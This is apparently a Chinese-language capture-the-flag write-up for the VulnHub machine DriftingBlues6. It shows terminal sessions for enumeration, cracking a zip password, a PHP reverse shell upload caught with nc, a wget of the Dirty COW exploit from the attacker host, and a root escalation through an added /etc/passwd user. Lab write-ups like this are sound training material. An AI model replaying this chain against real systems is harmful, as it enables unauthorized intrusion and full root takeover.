---
date: 2023-08-06T20:37:11+08:00
title : 'VulnHub-driftingblues6'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Mon Aug  7 11:35:55 2023 as: nmap -sT -sC -sV -O -A -p80 -o reports/nmap-details 192.168.56.123
Nmap scan report for 192.168.56.123
Host is up (0.00062s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.2.22 ((Debian))
|_http-title: driftingblues
| http-robots.txt: 1 disallowed entry
|_/textpattern/textpattern
|_http-server-header: Apache/2.2.22 (Debian)
MAC Address: 08:00:27:92:AA:D5 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X
OS CPE: cpe:/o:linux:linux_kernel:3
OS details: Linux 3.2 - 3.16
Network Distance: 1 hop

$ gobuster dir -u http://192.168.56.123 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/index.html           (Status: 200) [Size: 750]
/.php                 (Status: 403) [Size: 286]
/index                (Status: 200) [Size: 750]
/.html                (Status: 403) [Size: 287]
/db                   (Status: 200) [Size: 53656]
/robots               (Status: 200) [Size: 110]
/robots.txt           (Status: 200) [Size: 110]
/spammer.zip          (Status: 200) [Size: 179]
/spammer              (Status: 200) [Size: 179]

$ zip2john spammer.zip > spammer.zip.hash
$ sudo john --wordlist=/usr/share/wordlists/rockyou.txt spammer.zip.hash
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
myspace4         (spammer.zip/creds.txt)
1g 0:00:00:00 DONE (2023-08-07 11:46) 25.00g/s 614400p/s 614400c/s 614400C/s christal..280789
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

$ unzip spammer.zip
Archive:  spammer.zip
[spammer.zip] creds.txt password: myspace4
 extracting: creds.txt

$ cat robots.txt
User-agent: *
Disallow: /textpattern/textpattern

dont forget to add .zip extension to your dir-brute
;)
```

访问http://192.168.56.123/textpattern/textpattern/

可以看到是一个登录页面

我们使用这组凭据尝试登录

登陆成功！

会回显时区不对的提示信息，我们直接屏蔽掉就行

```text
Content > Files 能够上传文件
```

我们进行上传reverse-shell

根据查找的后台目录信息基本可以确定我们上传的shell.php文件在

```text
http://192.168.56.123/textpattern/files/shell.php
```

nc监听，在浏览器中执行后成功获得反弹shell

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.56.121] from (UNKNOWN) [192.168.56.123] 49637
Linux driftingblues 3.2.0-4-amd64 #1 SMP Debian 3.2.78-1 x86_64 GNU/Linux
 05:58:27 up 28 min,  0 users,  load average: 0.00, 0.13, 0.50
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@driftingblues:/$ uname -a
Linux driftingblues 3.2.0-4-amd64 #1 SMP Debian 3.2.78-1 x86_64 GNU/Linux

$ searchsploit kernel -m 40839
[!] Could not find EDB-ID #

  Exploit: Linux Kernel 2.6.22 < 3.9 - 'Dirty COW' 'PTRACE_POKEDATA' Race Condition Privilege Escalation (/etc/passwd Method)
      URL: https://www.exploit-db.com/exploits/40839
     Path: /usr/share/exploitdb/exploits/linux/local/40839.c
    Codes: CVE-2016-5195
 Verified: True
File Type: C source, ASCII text
Copied to: /home/kali/Vuln_Targets/driftingblues6/40839.c


www-data@driftingblues:/tmp$  wget http://192.168.56.121/dirty.c
--2023-08-07 06:08:03--  http://192.168.56.121/dirty.c
Connecting to 192.168.56.121:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 4814 (4.7K) [text/x-csrc]
Saving to: `dirty.c'

100%[======================================>] 4,814       --.-K/s   in 0.001s

2023-08-07 06:08:03 (4.37 MB/s) - `dirty.c' saved [4814/4814]

www-data@driftingblues:/tmp$ gcc -pthread dirty.c -o dirty -lcrypt

www-data@driftingblues:/tmp$ ./dirty
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password: 123

Complete line:
firefart:fiRbwOlRgkx7g:0:0:pwned:/root:/bin/bash

mmap: 7f88c238c000
```

会卡住，我们直接终止回话，重新获得shell

```text
www-data@driftingblues:/$ cat /etc/passwd
firefart:fiRbwOlRgkx7g:0:0:pwned:/root:/bin/bash
/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
proxy:x:13:13:proxy:/bin:/bin/sh
www-data:x:33:33:www-data:/var/www:/bin/sh
backup:x:34:34:backup:/var/backups:/bin/sh
list:x:38:38:Mailing List Manager:/var/list:/bin/sh
irc:x:39:39:ircd:/var/run/ircd:/bin/sh
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
libuuid:x:100:101::/var/lib/libuuid:/bin/sh
Debian-exim:x:101:103::/var/spool/exim4:/bin/false
mysql:x:102:105:MySQL Server,,,:/nonexistent:/bin/false
```

可以看到内核已经操作成功了

```text
www-data@driftingblues:/$ su firefart
Password: 123

firefart@driftingblues:/# id
uid=0(firefart) gid=0(root) groups=0(root)
```

提权成功！

```text
firefart@driftingblues:~# cat flag.txt

░░░░░░▄▄▄▄▀▀▀▀▀▀▀▀▄▄▄▄▄▄▄
░░░░░█░░░░░░░░░░░░░░░░░░▀▀▄
░░░░█░░░░░░░░░░░░░░░░░░░░░░█
░░░█░░░░░░▄██▀▄▄░░░░░▄▄▄░░░░█
░▄▀░▄▄▄░░█▀▀▀▀▄▄█░░░██▄▄█░░░░█
█░░█░▄░▀▄▄▄▀░░░░░░░░█░░░░░░░░░█
█░░█░█▀▄▄░░░░░█▀░░░░▀▄░░▄▀▀▀▄░█
░█░▀▄░█▄░█▀▄▄░▀░▀▀░▄▄▀░░░░█░░█
░░█░░░▀▄▀█▄▄░█▀▀▀▄▄▄▄▀▀█▀██░█
░░░█░░░░██░░▀█▄▄▄█▄▄█▄▄██▄░░█
░░░░█░░░░▀▀▄░█░░░█░█▀█▀█▀██░█
░░░░░▀▄░░░░░▀▀▄▄▄█▄█▄█▄█▄▀░░█
░░░░░░░▀▄▄░░░░░░░░░░░░░░░░░░░█
░░▐▌░█░░░░▀▀▄▄░░░░░░░░░░░░░░░█
░░░█▐▌░░░░░░█░▀▄▄▄▄▄░░░░░░░░█
░░███░░░░░▄▄█░▄▄░██▄▄▄▄▄▄▄▄▀
░▐████░░▄▀█▀█▄▄▄▄▄█▀▄▀▄
░░█░░▌░█░░░▀▄░█▀█░▄▀░░░█
░░█░░▌░█░░█░░█░░░█░░█░░█
░░█░░▀▀░░██░░█░░░█░░█░░█
░░░▀▀▄▄▀▀░█░░░▀▄▀▀▀▀█░░█

congratulations!
```
